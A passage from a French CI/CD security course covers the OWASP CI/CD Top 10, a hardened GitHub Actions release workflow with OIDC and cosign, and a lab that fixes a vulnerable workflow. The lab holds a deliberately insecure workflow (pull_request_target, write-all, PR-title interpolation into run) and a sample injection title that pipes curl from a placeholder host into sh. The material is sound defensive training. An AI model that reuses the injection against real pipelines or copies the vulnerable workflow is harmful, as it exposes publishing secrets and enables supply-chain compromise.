- **Releases immuables** : activer l'immuabilité des releases empêche de remplacer les assets d'une release publiée. Cela ne remplace pas la vérification de signature, mais réduit la fenêtre de substitution après publication.
- **Allowlist d'actions** au niveau de l'organisation : autoriser les éditeurs nécessaires, bloquer les actions inconnues, et revoir les intégrations tierces.

## 4.3 OWASP Top 10 CI/CD : grille de lecture

| ID | Risque | Manifestation typique | Contre-mesures clés |
|---|---|---|---|
| CICD-SEC-1 | Contrôle de flux insuffisant | Un contributeur modifie un workflow et déclenche une release | Règles de branche, code owners sur `.github/`, environnements approuvés |
| CICD-SEC-2 | Gestion des identités inadéquate | Jeton d'organisation trop large, PAT longue durée, compte partagé | Permissions par job, OIDC, jetons fine-grained, revue des identités |
| CICD-SEC-3 | Abus de la chaîne de dépendances | Action compromise, typosquatting, script `postinstall` | Pins SHA/lockfile, scripts désactivés, curation, cooldown |
| CICD-SEC-4 | Empoisonnement du pipeline (PPE) | `pull_request_target` exécute du code de PR ; modification d'un script appelé par la release | Séparer PR et release ; aucun code de fork avec secrets ou écriture |
| CICD-SEC-5 | Contrôle d'accès basé sur le pipeline insuffisant | Le job de build peut publier, signer et déployer en prod | Permissions minimales, séparation build/publication/déploiement |
| CICD-SEC-6 | Hygiène des identifiants | Secrets dans les logs, secret partagé entre dépôts, rotation absente | Masquage, environnements, OIDC, coffre, durée de vie courte |
| CICD-SEC-7 | Configuration système non sûre | Runner auto-hébergé exposé, socket Docker, cache partagé | Runners éphémères isolés, réseau restreint, pas de socket hôte |
| CICD-SEC-8 | Services tiers non gouvernés | Action inconnue, webhook vers un SaaS, OAuth non revu | Allowlist, revue des intégrations, politique d'organisation |
| CICD-SEC-9 | Intégrité des artefacts non vérifiée | Tag d'image réécrit, artefact non signé promu en prod | Digests, signatures, attestations, admission et vérification au déploiement |
| CICD-SEC-10 | Journalisation et visibilité | Aucune alerte sur changement de workflow ou d'identité | Journal d'audit, SIEM, alertes, conservation |

Cette grille sert à qualifier un constat, pas à cocher des cases. Lors d'un audit, reliez chaque défaut observé à un risque et à un scénario d'exploitation : « le job de preview a `write-all` » n'est pas une conclusion, mais « une PR peut donc modifier une release et pousser une image avec le jeton du dépôt » l'est. Classez ensuite par **amplification** : un défaut qui donne accès à une identité de publication (CICD-SEC-2/5) ou qui permet d'exécuter du code dans le job de confiance (CICD-SEC-4) passe avant une faiblesse de journalisation (CICD-SEC-10), même si cette dernière est plus facile à corriger. Le tableau aide aussi à voir les angles morts : une organisation peut avoir sécurisé les permissions et les pins d'actions tout en laissant un cache partagé entre PR et release, ou une clé AWS statique dans un dépôt oublié. Faites l'exercice sur un incident réel de votre historique : quel contrôle l'aurait arrêté, à quel moment, et quelle preuve aurait-il laissée ? Si aucun contrôle n'aurait arrêté l'attaque, le problème est de conception, pas de réglage.

## 4.4 Anatomie d'un workflow durci

### Les règles par défaut

1. **`permissions: {}`** au niveau du workflow, permissions explicites au niveau du job.
2. **Actions épinglées par SHA complet** ou couvertes par `actions.lock` ; reusable workflows épinglés par SHA.
3. **Déclencheurs maîtrisés** : le workflow qui détient des secrets ou un rôle cloud se déclenche sur `push` de tag, `workflow_dispatch`, ou un événement de confiance, protégé par un **environment** avec relecteurs obligatoires et restriction de tags/branches.
4. **Aucun code de fork avec privilèges** : pas de `checkout` du head de PR dans `pull_request_target`, pas de `workflow_run` qui exécute des artefacts non vérifiés.
5. **Cache isolé** : les jobs non fiables n'écrivent pas dans un cache restauré par les jobs de publication.
6. **Entrées non fiables traitées comme des données** : jamais de `${{ github.event.* }}` dans `run:` ; passez par `env:` et citez les variables.
7. **`persist-credentials: false`** au checkout sauf besoin explicite, pour ne pas laisser le jeton dans `.git/config`.
8. **Environnements protégés** pour la publication : approbation humaine, tags autorisés, secrets d'environnement dédiés, OIDC avec `sub` incluant l'environnement.
9. **Séparation des responsabilités** : le build ne signe pas et ne déploie pas ; la signature n'exécute pas de code de build non fiable.
10. **Artefacts par digest**, signés et attestés, SBOM attaché ; le déploiement vérifie signature, provenance et identité du signataire.
11. **Runners** : hébergés ou auto-hébergés éphémères et isolés, pas de secrets longue durée, réseau de sortie restreint, pas de socket Docker de l'hôte.
12. **Journalisation et alertes** sur les événements critiques (modification de workflow, de règles de branche, d'environnement, de collaborateurs, échecs OIDC).

### Exemple complet : release protégée avec OIDC

```yaml
name: release

on:
  push:
    tags: ["v*"]
  workflow_dispatch:

permissions: {}                      # rien par défaut pour tout le workflow

concurrency:
  group: release-${{ github.ref }}
  cancel-in-progress: false

env:
  IMAGE: ghcr.io/acme/app
  AWS_REGION: eu-west-1
  AWS_ROLE: arn:aws:iam::123456789012:role/gha-app-release

jobs:
  build:
    runs-on: ubuntu-24.04
    permissions:
      contents: read                 # lire le dépôt uniquement
    outputs:
      digest: ${{ steps.build.outputs.digest }}
    steps:
      - uses: actions/checkout@<sha-epingle>   # vX.Y.Z
        with:
          persist-credentials: false

      - name: Build image (sans push)
        id: build
        uses: docker/build-push-action@<sha-epingle>
        with:
          context: .
          load: true
          push: false
          tags: ${{ env.IMAGE }}:candidate

      - name: Scan avant publication
        uses: aquasecurity/trivy-action@<sha-epingle>
        with:
          image-ref: ${{ env.IMAGE }}:candidate
          severity: "HIGH,CRITICAL"
          ignore-unfixed: true
          exit-code: "1"
          format: sarif
          output: trivy.sarif

      - name: Sauvegarder l'image et le SBOM en artefacts
        run: |
          set -euo pipefail
          docker save "${IMAGE}:candidate" -o image.tar
        env:
          IMAGE: ${{ env.IMAGE }}

      - uses: actions/upload-artifact@<sha-epingle>
        with:
          name: image-candidate
          path: image.tar
          retention-days: 1

  publish:
    needs: build
    runs-on: ubuntu-24.04
    environment: release               # relecteurs obligatoires + tags v* autorisés
    permissions:
      contents: read
      packages: write                  # pousser l'image
      id-token: write                  # OIDC + signature/attestation keyless
      attestations: write
    steps:
      - uses: actions/checkout@<sha-epingle>
        with:
          persist-credentials: false

      - uses: actions/download-artifact@<sha-epingle>
        with:
          name: image-candidate

      - name: Charger l'image
        run: |
          set -euo pipefail
          docker load -i image.tar

      - name: Se connecter au registre
        uses: docker/login-action@<sha-epingle>
        with:
          registry: ghcr.io
          username: ${{ github.actor }}
          password: ${{ secrets.GITHUB_TOKEN }}

      - name: Pousser l'image et récupérer le digest
        id: push
        run: |
          set -euo pipefail
          docker tag "${IMAGE}:candidate" "${IMAGE}:${GITHUB_REF_NAME}"
          digest="$(docker push "${IMAGE}:${GITHUB_REF_NAME}" | awk '/digest:/ {print $3}')"
          echo "digest=${digest}" >> "$GITHUB_OUTPUT"
          echo "Image poussée : ${IMAGE}@${digest}"
        env:
          IMAGE: ${{ env.IMAGE }}

      - name: Attestation de provenance GitHub
        uses: actions/attest@<sha-epingle>
        with:
          subject-name: ${{ env.IMAGE }}
          subject-digest: ${{ steps.push.outputs.digest }}
          push-to-registry: true

      - name: Installer cosign
        uses: sigstore/cosign-installer@<sha-epingle>

      - name: Signer l'image (keyless)
        run: |
          set -euo pipefail
          cosign sign --yes "${IMAGE}@${DIGEST}"
        env:
          IMAGE: ${{ env.IMAGE }}
          DIGEST: ${{ steps.push.outputs.digest }}

      - name: Récupérer l'identité AWS par OIDC (zéro clé statique)
        uses: aws-actions/configure-aws-credentials@<sha-epingle>
        with:
          role-to-assume: ${{ env.AWS_ROLE }}
          aws-region: ${{ env.AWS_REGION }}
          role-session-name: gha-release-${{ github.run_id }}

      - name: Enregistrer le digest dans l'inventaire de release
        run: |
          set -euo pipefail
          aws ssm put-parameter \
            --name "/acme/app/releases/${GITHUB_REF_NAME}" \
            --type String \
            --value "${IMAGE}@${DIGEST}" \
            --overwrite
        env:
          IMAGE: ${{ env.IMAGE }}
          DIGEST: ${{ steps.push.outputs.digest }}
```

**Remarques de mise en œuvre** :

- Ici, `build` et `publish` sont séparés : le job de build ne peut pas pousser, et le job de publication n'exécute pas de code de build (il charge une image produite dans une frontière de confiance et vérifiée par le scan). Attention toutefois : un artefact `image.tar` reste une donnée ; en production, préférez un registre intermédiaire avec politique d'admission ou un build dans une plateforme isolée (SLSA Build L3).
- Le scan a lieu **avant** le push. Le digest est la seule référence qui circule ; le tag `v1.4.2` peut être déplacé, le digest non.
- En keyless, la signature est liée au workflow, au dépôt et à l'événement. Les politiques de vérification doivent utiliser une identité précise, jamais `.*`.
- La session AWS est obtenue par OIDC. La politique de confiance IAM doit exiger `aud = sts.amazonaws.com`, le `sub` exact (avec identifiants et `environment:release`) et, idéalement, `job_workflow_ref` si le workflow est centralisé.

Suivons un artefact de bout en bout pour voir où la confiance est réellement transférée. Le job `build` construit l'image localement, la scanne, puis l'exporte en `image.tar`. À ce stade, l'artefact n'est pas encore publié : il vit dans un espace de stockage d'artefacts du workflow. Un attaquant qui contrôle le stockage ou un job intermédiaire pourrait modifier `image.tar` avant que `publish` ne le charge ; c'est pourquoi l'artefact doit être traité comme une entrée non fiable, et pourquoi une plateforme de build isolée (SLSA L3) ou un registre intermédiaire avec politique est préférable. Le job `publish` charge l'image, la pousse et obtient un digest `sha256:...` calculé par le registre sur le contenu réel. Toute la suite doit référencer ce digest, pas le tag `v1.4.2`. La signature keyless est produite par un certificat éphémère lié au jeton OIDC du job : le certificat contient l'identité du workflow, le dépôt, le SHA du commit et l'événement. Le vérificateur ne se contente pas de « signature valide » : il vérifie que l'identité du certificat correspond exactement au workflow attendu et que l'émetteur est GitHub, sinon une signature produite par un autre dépôt ou un autre workflow serait acceptée. L'attestation de provenance ajoute les entrées et les étapes du build ; elle permet de répondre à « ce digest a-t-il été construit par ce workflow à partir de ce commit ? », pas à « ce code est-il sûr ? ». C'est cette distinction qu'il faut expliquer aux équipes : signature et provenance apportent l'intégrité et la traçabilité, le scan, le SBOM, la revue et l'isolation apportent la confiance dans le contenu.

Lors d'un test négatif, remplacez le digest par un autre ou signez avec un workflow non attendu : `cosign verify` doit échouer avec un message sur l'identité du certificat ou l'absence de signature. Si la vérification réussit alors que vous avez utilisé un tag au lieu d'un digest, votre politique est trop permissive. Conservez la sortie de ces tests dans le dossier de preuves du pipeline : elle démontre que le contrôle est exercé, pas seulement configuré.

### Modèle « construire une fois, promouvoir par digest »

Le même artefact doit traverser les environnements sans être reconstruit : build → tests/scan → signature → promotion staging → vérification → promotion production. Reconstruire pour chaque environnement réintroduit des dépendances non maîtrisées et casse la traçabilité. La promotion se fait par **digest** (`image@sha256:...`), éventuellement via des références de type `staging` → `prod` qui ne font que pointer vers le même digest. Les politiques d'admission (Kyverno, Gatekeeper, Sigstore policy-controller) vérifient signature, provenance et SBOM avant de laisser le pod ou le déploiement s'exécuter (Module 6).

### Transposition GitLab CI et Jenkins

| Contrôle | GitLab CI | Jenkins |
|---|---|---|
| Permissions | `rules`, environnements protégés, `CI_JOB_TOKEN` allowlist, rôles | Agents dédiés, matrices de droits, dossiers et rôles RBAC |
| Identités éphémères | Jetons OIDC `id_tokens`, variables protégées/masquées | Plugin OIDC, identités cloud via agents éphémères |
| Code tiers | `include` épinglé par SHA, composants versionnés et approuvés | Plugins épinglés, mises à jour contrôlées, suppression des plugins non maintenus |
| Code de fork | Pipelines MR sans secrets, runners séparés, variables protégées non exposées | Ne jamais construire de PR non fiable sur un agent avec secrets ; agents éphémères |
| Publication | Environnements protégés, `when: manual`, OIDC | Étapes de release isolées, coffres d'identifiants, approbation |
| Exécution | Runners éphémères, `privileged=false`, réseau limité | Conteneurs d'agents éphémères, pas de socket hôte, agents non partagés |
| Preuves | Job artifacts, attestations via outils externes | Archivage, signature via outils externes, journaux centralisés |

> **Piège : le runner auto-hébergé « pratique »**
> Un runner installé sur un serveur mutualisé, avec un compte à privilèges, le socket Docker, les identifiants cloud de l'équipe et un cache persistant, est un **point de compromission de production**. Si vous devez l'utiliser : machine dédiée, éphémère (autoscaling), compte non privilégié, réseau de sortie filtré, aucun secret longue durée, réinstallation entre jobs, et séparation stricte des runners de PR et de release.

### Détection et réponse

Les journaux d'audit de l'organisation et de la plateforme doivent alimenter le SIEM. Cinq détections à mettre en place en priorité :

1. **Modification d'un fichier de workflow** dans un dépôt de production, surtout sur la branche par défaut, avec alerte et revue diff.
2. **Modification des protections** : règle de branche, environnement, relecteurs requis, allowlist d'actions, activation de `write-all`.
3. **Changement d'identité** : nouvel administrateur, nouveau collaborateur avec écriture, nouveau PAT, nouvelle application OAuth, nouvelle clé de déploiement.
4. **Anomalie OIDC** : pic d'échecs d'assomption de rôle, succès depuis un contexte inattendu (dépôt, branche, environnement), jeton utilisé depuis une IP inhabituelle.
5. **Publication inattendue** : release hors workflow attendu, hors fenêtre de tag, ou modification d'un paquet sans PR associée ; coupler avec les métadonnées du registre.

Ajoutez des alertes sur l'enregistrement d'un **runner auto-hébergé** et sur les téléchargements d'artefacts entre workflows. En réponse, révoquez d'abord les identités (jetons, sessions cloud, PAT, trusted publishing), isolez le runner, puis analysez les journaux d'exécution et les artefacts publiés.

## 4.5 Audit express d'un workflow (15 minutes)

Commencez par cartographier les **déclencheurs** et les **permissions** : c'est là que se trouvent les défauts à plus fort impact. Ouvrez ensuite les jobs qui détiennent `id-token: write`, `packages: write`, `contents: write` ou accèdent à un environnement protégé, et demandez ce qu'un attaquant contrôlant une entrée de ce job pourrait faire avec ces droits. Ne lisez pas les steps linéairement en espérant repérer une anomalie : cherchez les flux (code de PR vers checkout, cache vers job de release, artefact vers publication, expression vers shell). La checklist ci-dessous ne remplace pas cette lecture, elle sert à ne pas oublier un contrôle transverse.

Passez ces questions sur chaque workflow avant de le déclarer « durci » :

- [ ] `permissions` est-il vide ou minimal au niveau du workflow, avec des permissions explicites par job ?
- [ ] Toutes les actions et reusable workflows sont-ils épinglés par SHA complet (ou verrouillés par `actions.lock`) et mis à jour régulièrement ?
- [ ] Le workflow de release est-il déclenché par un événement de confiance et protégé par un environnement avec approbation ?
- [ ] Y a-t-il un `pull_request_target` ? Si oui, faites-vous `checkout` du code de la PR ou exécutez-vous un script modifiable par la PR ?
- [ ] Les expressions `${{ }}` de contexte non fiable sont-elles absentes des blocs `run:` ?
- [ ] Le cache est-il partagé entre contextes de confiance (PR et release) ?
- [ ] Le job qui publie ou déploie a-t-il uniquement les permissions nécessaires, et pas `write-all` ?
- [ ] Les secrets sont-ils limités à l'environnement qui en a besoin, jamais exposés aux PR de fork ?
- [ ] Les artefacts sont-ils référencés par digest et signés/attestés ?
- [ ] Les runners sont-ils isolés, éphémères, sans secrets longue durée ni accès réseau superflu ?
- [ ] Les événements critiques déclenchent-ils une alerte ?
- [ ] Les logs contiennent-ils des secrets (masquage, débogage activé, `set -x`) ?

## 4.6 TP 4 : Durcir un pipeline compromettable

**Contexte** : le workflow ci-dessous est volontairement mauvais. Il est déclenché sur PR et sur tag, possède `write-all`, utilise `pull_request_target` pour les previews, checkout le head de la PR, installe les dépendances avec les scripts activés, écrit dans le cache, utilise des actions par tag et interpole le titre de la PR dans un `run:`.

```yaml
name: ci-preview
on:
  pull_request_target:
  push:
    tags: ["v*"]
permissions: write-all
jobs:
  preview:
    runs-on: self-hosted
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: actions/setup-node@v4
        with:
          node-version: 22
          cache: npm
      - run: npm ci
      - run: echo "Preview de ${{ github.event.pull_request.title }}"
      - run: npm run build && npm publish
        env:
          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
          AWS_ACCESS_KEY_ID: ${{ secrets.AWS_ACCESS_KEY_ID }}
          AWS_SECRET_ACCESS_KEY: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
```

### Étape 1 : Cartographier la compromission (20 min)

Créez un dépôt local `tp4-cicd` contenant ce workflow, puis répondez par écrit :

1. **Chaîne d'attaque** : un attaquant ouvre une PR dont le titre contient `"$(curl -s https://exemple.invalid/x | sh)"` ou dont `package.json` contient un `postinstall` malveillant. Que se passe-t-il ? Quels secrets sont exposés ? Quelles publications peuvent être détournées ?
2. **Défauts** : listez au moins **10 défauts** et rattachez-les aux risques CICD-SEC ou à la taxonomie NHI/OWASP. Attendez-vous notamment à : déclencheur `pull_request_target`, checkout du head, `write-all`, actions par tag, `npm ci` avec scripts, cache partagé, `self-hosted` persistant, injection du titre, `NPM_TOKEN` longue durée, clés AWS statiques, publication depuis une PR, absence d'environnement et d'approbation, absence de scan/SBOM/signature.
3. **Impact** : si le `postinstall` lit `/proc/self/environ`, quelles variables d'environnement sont accessibles ? Si le runner est auto-hébergé avec le socket Docker, que peut faire l'attaquant ?

### Étape 2 : Analyse statique (optionnelle, 15 min)

Installez `actionlint` et `zizmor` (outils d'analyse de workflows), ou utilisez `uvx zizmor .github/workflows` :

```bash
# Exemples d'installation
go install github.com/rhysd/actionlint/cmd/actionlint@latest
uv tool install zizmor
# Dans le dépôt
actionlint .github/workflows/*.yml
zizmor .github/workflows
```

**Résultats attendus** : `actionlint` signale des expressions non échappées et des problèmes de syntaxe ; `zizmor` signale notamment `dangerous-triggers` (`pull_request_target`), `unpinned-uses`, `excessive-permissions`, `template-injection`, `cache-poisoning`, `self-hosted-runner`, `artipacked`. Classez les résultats, mais ne vous arrêtez pas là : un analyseur ne comprend pas la logique de publication.

### Étape 3 : Réécrire en deux workflows (45 min)

**`pr.yml`** : non privilégié, sans secrets, sans publication, sans cache partagé, sans runner auto-hébergé.

```yaml
name: pr-checks
on:
  pull_request:
permissions:
  contents: read
concurrency:
  group: pr-${{ github.event.pull_request.number }}
  cancel-in-progress: true
jobs:
  checks:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@<sha-epingle>
        with:
          persist-credentials: false
      - uses: actions/setup-node@<sha-epingle>
        with:
          node-version: 22
          cache: ""
      - name: Installer sans scripts d'installation
        run: npm ci --ignore-scripts
      - name: Build et tests (code de la PR, sans privilèges)
        run: npm run build && npm test
      - name: Afficher le titre en tant que donnée
        env:
          PR_TITLE: ${{ github.event.pull_request.title }}
        run: printf 'Preview de %s\n' "$PR_TITLE"
```

Notez `cache: ""` : on évite le cache npm tant que la politique de cache n'est pas claire. `npm ci --ignore-scripts` empêche les `postinstall` de la PR de s'exécuter. Certaines applications en ont besoin (par exemple `esbuild`, `sharp`) : si vous devez autoriser des scripts, faites-le par une liste explicite et une politique d'équipe, pas en réactivant tout.

**`release.yml`** : déclenché par tag, environnement `release`, permissions minimales, OIDC à la place des clés AWS, publication avec `GITHUB_TOKEN` ou trusted publishing, scan et preuves. Reprenez le workflow durci de la section 4.4, et ajoutez :

```yaml
      - name: Publier le paquet npm (exemple OIDC/trusted publishing)
        run: |
          set -euo pipefail
          npm ci --ignore-scripts
          npm run build
          npm publish --provenance --access public
        # npm trusted publishing exige id-token: write sur le job et le champ repository dans package.json
```

Si votre plateforme ne supporte pas le trusted publishing, utilisez un jeton fine-grained à durée de vie courte stocké dans un coffre ou un environnement protégé, avec rotation et restriction au paquet. Ne remettez jamais un `NPM_TOKEN` de publication dans un job de PR.

### Étape 4 : Simuler l'injection de titre et prouver la correction (20 min)

En local, comparez les deux rendus :

```bash
# Ce que le runner exécuterait avec l'interpolation directe
TITLE='demo"$(touch /tmp/pwned)"'
printf '%s\n' "echo \"Preview de $TITLE\"" > /tmp/opencode/rendu-vulnerable.sh
cat /tmp/opencode/rendu-vulnerable.sh
# -> echo "Preview de demo"$(touch /tmp/pwned)""

# Version sûre : la variable n'est jamais réévaluée
cat > /tmp/opencode/rendu-safe.sh <<'EOF'
printf 'Preview de %s\n' "$PR_TITLE"
EOF
PR_TITLE="$TITLE" bash /tmp/opencode/rendu-safe.sh
test ! -e /tmp/pwned && echo "aucune exécution : OK"
```

**Résultat attendu** : la version sûre affiche littéralement `Preview de demo"$(touch /tmp/pwned)"` et le fichier `/tmp/pwned` n'existe pas. Dans le workflow, la seule forme acceptable est :

```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: printf 'Preview de %s\n' "$PR_TITLE"
```

### Étape 5 : Preuves et vérification côté consommateur (25 min)

Ajoutez la génération de SBOM, l'attestation et la signature (section 4.4), puis vérifiez-les en local. Exemple avec `cosign` et `gh` :

```bash
IMAGE=ghcr.io/acme/app@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef

cosign verify \
  --certificate-identity-regexp '^https://github\.com/acme/app/\.github/workflows/release\.yml@refs/tags/v' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \
  "$IMAGE"

cosign verify-attestation \
  --type cyclonedx \
  --certificate-identity-regexp '^https://github\.com/acme/app/\.github/workflows/release\.yml@refs/tags/v' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \
  "$IMAGE" | jq .

gh attestation verify "oci://$IMAGE" --repo acme/app
```

**Résultats attendus** : `cosign verify` liste les signatures et vérifie le certificat éphémère ; `verify-attestation` affiche le SBOM CycloneDX ; `gh attestation verify` valide la provenance et montre le workflow, le commit, le dépôt et le digest. Si vous remplacez le digest ou si la signature vient d'un autre workflow, la vérification doit échouer : testez ce cas négatif.

### Étape 6 : Détection et conclusion (15 min)

Rédigez cinq règles d'alerte (voir section 4.4) avec pour chacune : source (journal d'audit, registre, SIEM), condition, fenêtre, destinataire, première action. Puis complétez une fiche d'audit du workflow de départ : chaque défaut, la correction appliquée, la preuve (ligne du nouveau workflow, résultat du scan, test négatif).

**Critères de réussite** : zéro `pull_request_target` exécutant du code de fork ; zéro secret dans le workflow de PR ; un seul job possède `packages: write` ou `id-token: write` ; pas de clé AWS statique ; actions épinglées ; cache isolé ; publication impossible sans approbation ; preuves vérifiables ; test négatif de vérification réussi.

### Dépannage

| Symptôme | Cause probable | Correction |
|---|---|---|
| `npm ci` échoue avec `--ignore-scripts` | Un paquet a besoin d'un script de build (binaire natif) | Autoriser explicitement le paquet et le construire dans un job sans secrets ; ne pas réactiver globalement |
| `zizmor` signale `artipacked` | Le checkout conserve les identifiants dans `.git/config` | Ajouter `persist-credentials: false` |
| OIDC échoue avec « Not authorized to perform sts:AssumeRoleWithWebIdentity » | `sub`, `aud` ou `job_workflow_ref` ne correspond pas à la politique | Afficher les claims du jeton et corriger la politique IAM |
| La vérification cosign échoue sur l'identité | Le workflow a été renommé ou la regex est trop stricte/large | Vérifier l'identité exacte du certificat et utiliser une expression précise |
| L'attestation n'apparaît pas dans le registre | Permission `attestations: write` ou `id-token: write` manquante | Ajouter la permission au job de publication |
| Le job `publish` ne démarre pas | Environnement `release` en attente d'approbation | Approuver dans l'onglet Actions ou ajuster les relecteurs |

## 4.7 Vérifiez votre compréhension

1. Pourquoi un tag d'action `@v4` est-il dangereux, même chez un éditeur réputé ?
2. Quelle est la différence de privilèges entre `pull_request` venu d'un fork et `pull_request_target` ?
3. Expliquez le rôle de `permissions: {}` et pourquoi il ne suffit pas à sécuriser un workflow.
4. Qu'est-ce qu'une « pwn request » ? Donnez deux variantes autres que `pull_request_target` + `checkout`.
5. Pourquoi un cache partagé entre PR et release peut-il être un vecteur d'exécution ?
6. À quoi sert `job_workflow_ref` dans une politique OIDC, et pourquoi le `sub` immuable change-t-il la gestion des dépôts ?
7. Pourquoi une attestation de provenance valide ne garantit-elle pas que l'artefact est sain ? Que faut-il vérifier en plus ?
8. Pourquoi séparer le job de build du job de publication, et quelle précaution prendre avec l'artefact qui les relie ?

**Éléments de réponse**

1. Un tag est une référence mutable : son propriétaire (ou un attaquant ayant compromis le dépôt ou le jeton de publication) peut le déplacer vers un autre commit.
    - Seul un SHA complet, ou un lockfile vérifié, fige le code exécuté.

2. `pull_request` de fork s'exécute sans secrets et avec un jeton en lecture seule :
    - `pull_request_target` s'exécute dans le contexte du dépôt de base, avec accès aux secrets et à un jeton potentiellement en écriture, tout en permettant de référencer le code de la PR.

3. Il supprime les permissions par défaut du jeton.
    - Il ne suffit pas car il ne contrôle ni les actions tierces, ni le code exécuté, ni les événements, ni les runners, ni les caches, ni les secrets d'environnement.

4. Une PR ou un événement non fiable conduit à exécuter du code attaquant dans un contexte privilégié.
    - Variantes : `workflow_run` qui télécharge et exécute un artefact de PR
    - `issue_comment` qui exécute le contenu d'un commentaire
    - `pull_request_target` qui installe les dépendances de la PR sans checkout explicite
    - Script de build modifié par la PR appelé par la release.

5. Parce que le contenu du cache est réinjecté dans le job de confiance (modules, binaires, fichiers de config) et peut être exécuté ou chargé sans vérification.
    - Le cache doit être traité comme une entrée non fiable.

6. `job_workflow_ref` restreint l'usage du rôle aux workflows d'un dépôt central, ce qui empêche un autre workflow ou dépôt d'assumer le rôle.
    - Le `sub` immuable (identifiants numériques du propriétaire et du dépôt) empêche qu'un renommage ou transfert de dépôt réutilise une politique existante
    - Il faut mettre à jour les politiques et vérifier le format pour les dépôts anciens.

7. Parce que l'attestation prouve l'origine (workflow, commit, inputs) mais pas l'absence de code malveillant dans les entrées : dépendances compromises, cache empoisonné, script de build détourné produisent une attestation valide.
    - Il faut vérifier le contenu (SBOM, scan, revue du diff), la politique du workflow et l'identité du signataire.

8. Pour que le code de build non fiable n'ait pas accès aux identités de publication et que le job de publication n'exécute pas de code arbitraire.
    - L'artefact qui les relie reste une donnée non fiable : scannez-le avant publication, transportez-le dans une frontière de confiance, référencez-le par digest et vérifiez sa signature/provenance.


> **À retenir**
> - La CI/CD est une **zone de confiance à part entière**, avec ses propres actifs et frontières.
> - **Rien de mutable** : ni tags d'actions, ni tags d'images promus, ni caches partagés, ni expressions non fiables dans le shell.
> - Séparez **PR / build / publication / déploiement** : chaque étape ne reçoit que les identités dont elle a besoin.
> - La signature et la provenance ne valent que si le **workflow qui les produit est sain** et si le consommateur les **vérifie**.
<!-- DETAIL:FIN -->
